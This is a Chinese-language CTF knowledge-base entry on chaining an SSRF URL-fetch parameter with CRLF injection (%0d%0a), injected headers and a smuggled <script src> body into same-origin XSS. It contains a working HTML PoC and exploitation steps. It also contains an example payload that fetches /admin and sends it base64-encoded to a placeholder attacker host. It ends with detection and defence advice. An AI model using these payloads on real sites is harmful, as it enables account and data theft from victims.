---
id: ctf-web-ssrf-url-crlf-xss-protection-off-content-length-script
title: URL 抓取入口 path 参数的 URL 中 %0d%0a 注入 CRLF：加 X-XSS-Protection:0 与 Content-Length 把 <script src> 塞成请求体，借同源回显与 location.href 触发 XSS
type: scenario
domain: ctf
path: ctf/web
technique: ssrf-url-crlf-xss-protection-off-content-length-script
tags:
- ctf
- web
- ssrf
- crlf
- xss
- url-injection
- content-length
- x-xss-protection
- urllib
cve: []
severity: medium
confidence: low
status: verified
created: '2026-12-19'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1401
  verified_at: '2026-12-20T01:19:53+08:00'
  notes: 已对照原文 payload 核对；实现细节原文未给，按边界标注；未复现。
url: /docs/ctf/web/ctf-web-ssrf-url-crlf-xss-protection-off-content-length-script/
draft: false
kb_aliases:
- path 参数 URL CRLF 注入 XSS
- X-XSS-Protection:0 Content-Length 200
- '%0d%0a 注入 script 请求体'
- SSRF URL 换行 注入 响应体
- urllib CRLF XSS
- location.href 触发 抓取 URL XSS
---

## 一句话结论

`/path?path=<url>` 收 URL 并由服务端发起请求（URL 抓取/SSRF 入口）。在 URL 里塞 `%0d%0a` 做 CRLF 注入：`http://<host>:22/user%0d%0aX-XSS-Protection:0%0d%0aContent-Length:200%0d%0a%0d%0a<script src=http://<attacker>/c.js></script>` —— 请求行被换行截断后，`X-XSS-Protection:0` 关掉浏览器内置 XSS 过滤、`Content-Length:200` 声明正文长度、空行后的 `<script src=…>` 成为请求体；原文用 `<script>location.href='…/path?path=…'</script>` 让浏览器跳到带注入 URL 的 `/path` 地址，同源响应渲染出 script 即执行外部 JS（XSS）。

## 原理

- **CRLF 进入请求行**：Python urllib/urllib2（及部分 HTTP 客户端）把 URL 直接拼进 `GET <path> HTTP/1.1`，对 path/query 中 `%0d%0a` 解码后的 CR/LF 不拦截（CVE-2016-5699 等），换行会把后续内容解析成新的请求头/请求体。
- **注入头**：`X-XSS-Protection:0` 目的是让浏览器禁用内置 XSS 过滤器（老 Chrome/IE 对反射型 XSS 的过滤不再拦截）；`Content-Length:200` 给这段注入的请求声明一个体长。
- **注入体**：`%0d%0a%0d%0a`（空行）之后写 `<script src=http://<attacker>/c.js?…></script>`，作为请求体发给目标（原文 payload 的目标是同域 `:22` 的 `/user`）。
- **触发链**：原文 payload 外层是 `<script>location.href='http://<target>/path?path=<内层URL>'</script>`——浏览器访问 `/path?path=…` 时，服务端对 path 里的 URL 发请求并把结果/响应带回给浏览器；注入的 `<script src>` 落在同域响应里被解析执行，可加载攻击者 JS（窃 cookie、改写页面）。
- **要点**：必须 `%0d%0a%0d%0a` 两个换行才有空行分隔头与体；`%3Cscript%20src%3d…%3E%3C%2Fscript%3E` 要整体 percent 编码填进 `path` 参数，避免外层查询串早断。
- **原文边界**：文章只贴了这一条 payload，没有说明 `/path` 的实现、`:22` 端口是什么服务、响应如何回显以及 `X-XSS-Protection:0` 最终怎么进入浏览器响应头（推测由被请求服务回显请求头或入口透传响应头）；以上按 payload 结构还原，confidence 记 low。

## 触发条件

- 存在“服务端抓取用户给的 URL”入口（此处 query 参数 `path`），底层客户端不过滤 URL 中的 CR/LF（或入口对 `%0d%0a` 解码后未再编码）；
- 回显抓取结果时按 HTML 渲染，且浏览器会执行其中的 `<script src>`（无 CSP script-src 限制）；
- 对反射型 XSS 有 XSS 过滤器时，能注入 `X-XSS-Protection:0` 或以其他方式绕过；
- 攻击者可控外部 JS 地址（`<script src=//…>`）。

## 利用步骤

1. 准备外部 JS：`http://<attacker>/c.js`（如 `alert(document.domain)` 或 `fetch('/admin').then(r=>location='//attacker/?'+btoa(r))`）。
2. 构造内层 URL：把 `http://<host>:22/user` + CRLF + 两个头和空行 + `<script src=http://<attacker>/c.js></script>` 逐段 percent 编码，得到 `path` 值。
3. 让受害者访问 `http://<host>/path?path=<上一步 URL>`（原文用 `<script>location.href='…'</script>` 触发）。
4. 服务端抓取该 URL 时发出带注入头/体的请求，回显的响应在浏览器里执行 `<script src>` → XSS。

## PoC

```html
<script>
location.href='http://<target>/path?path=http://<target>:22/user%0d%0aX-XSS-Protection:0%0d%0aContent-Length:200%0d%0a%0d%0a%3Cscript%20src%3dhttp://<attacker>/c.js%3E%3C/script%3E';
</script>
```

- 内层 URL 解码后：`http://<target>:22/user\r\nX-XSS-Protection:0\r\nContent-Length:200\r\n\r\n<script src=http://<attacker>/c.js></script>`。

## 变体与关联

- **urllib CRLF 请求拆分/头注入**：[[web-generic-crlf-python-urllib-status-line-request-splitting-ssrf]]、[[web-generic-crlf-php-fsockopen-host-header-injection]]。
- **CRLF 注正文反射 XSS**：[[web-generic-crlf-location-302-body-xss-ws-scheme]]、[[web-generic-crlf-tiny-http-header-value-csp-bypass-csrf-xss]]、[[web-generic-cache-poisoning-origin-crlf-ie-edge-utf7-xss]]。
- **SSRF 转同源 XSS**：[[web-generic-ssrf-url-fetch-render-remote-svg-xss-file-read]]。
- **变体**：任何把用户 URL 交给不过滤 CRLF 的客户端（urllib、部分 PHP/Java HTTP 库）的抓取点都可试；注入体还可放 `<img onerror>`、`<svg onload>` 等；若浏览器有 CSP，先看能否注入响应头绕过。

## 检测与防御

- URL 抓取前解析并校验 scheme/host 白名单；对 URL 重新 percent 编码，拒绝含 `%0d`/`%0a` 或原始 CR/LF 的输入；
- 升级 urllib（CVE-2019-9740/9947 等）；出站走受控 HTTP 客户端；
- 回显抓取结果只返回 JSON/转义文本，禁止把原始响应按 HTML 渲染；加 CSP `default-src 'self'; script-src 'self'`；
- 检测：path 参数里出现 `%0d%0a`、`%3Cscript` 等编码序列，或出站请求行带异常头。
